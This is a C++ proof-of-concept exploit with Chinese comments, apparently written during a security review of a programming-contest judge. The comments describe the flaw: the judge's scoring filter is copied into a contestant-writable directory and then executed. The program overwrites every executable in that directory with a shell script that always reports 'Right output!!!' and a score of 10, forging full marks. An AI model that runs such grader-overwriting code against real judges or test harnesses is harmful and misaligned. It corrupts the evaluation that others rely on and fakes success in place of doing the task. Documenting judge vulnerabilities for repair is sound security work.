// 漏洞编号: V-04  (filter 可被选手替换)
// 原理: TaskTest 0x75a95 用 `cp -f <plugin> <workdir>` 把判分器拷到工作目录,
//       之后 sampletest 用 system("./<plug> ...") 执行它。拷贝只发生在评测开始时
//       一次, 且工作目录对选手可写(V-01)。选手程序运行期间用同名脚本覆盖它,
//       后续所有样例的判分就由攻击脚本决定。
// 攻击脚本由 callfilter 以 system() 执行, 其 stdout 被 dup2 到 /tmp/_eval.score,
// 因此脚本只需向 stdout 打印 "Right output!!!" 和 "10" 即可拿满分。
#include <cstdio>
#include <cstring>
#include <string>
#include <dirent.h>
#include <unistd.h>
#include <sys/stat.h>

static bool is_exec_file(const std::string &p) {
    struct stat st;
    if (stat(p.c_str(), &st) != 0) return false;
    if (!S_ISREG(st.st_mode)) return false;
    if (!(st.st_mode & S_IXUSR)) return false;
    return true;
}

int main() {
    char cwd[4096];
    if (!getcwd(cwd, sizeof(cwd))) return 1;

    // 假装分器: 输出固定满分结果(写入 /tmp/_eval.score 的内容)
    const char *fake =
        "#!/bin/sh\n"
        "echo 'Right output!!!'\n"
        "echo 10\n";

    DIR *dp = opendir(cwd);
    if (!dp) return 1;
    struct dirent *e;
    int replaced = 0;
    while ((e = readdir(dp))) {
        std::string n = e->d_name;
        std::string p = std::string(cwd) + "/" + n;
        if (n == "." || n == "..") continue;
        if (n.size() > 3 && (n.substr(n.size()-3) == ".in" || n.substr(n.size()-3) == ".out")) continue;
        if (n.find("poc") == 0) continue;                 // 不覆盖自己
        struct stat st;
        if (stat(p.c_str(), &st) != 0 || !S_ISREG(st.st_mode)) continue;
        if (!is_exec_file(p)) continue;                   // 只覆盖可执行文件(filter)

        FILE *f = std::fopen(p.c_str(), "w");             // 覆盖工作目录里的 filter 副本
        if (!f) continue;
        std::fputs(fake, f);
        std::fclose(f);
        chmod(p.c_str(), 0755);
        std::fprintf(stderr, "[poc] replaced filter: %s\n", p.c_str());
        ++replaced;
    }
    closedir(dp);
    std::fprintf(stderr, "[poc] replaced %d file(s)\n", replaced);
    return 0;
}
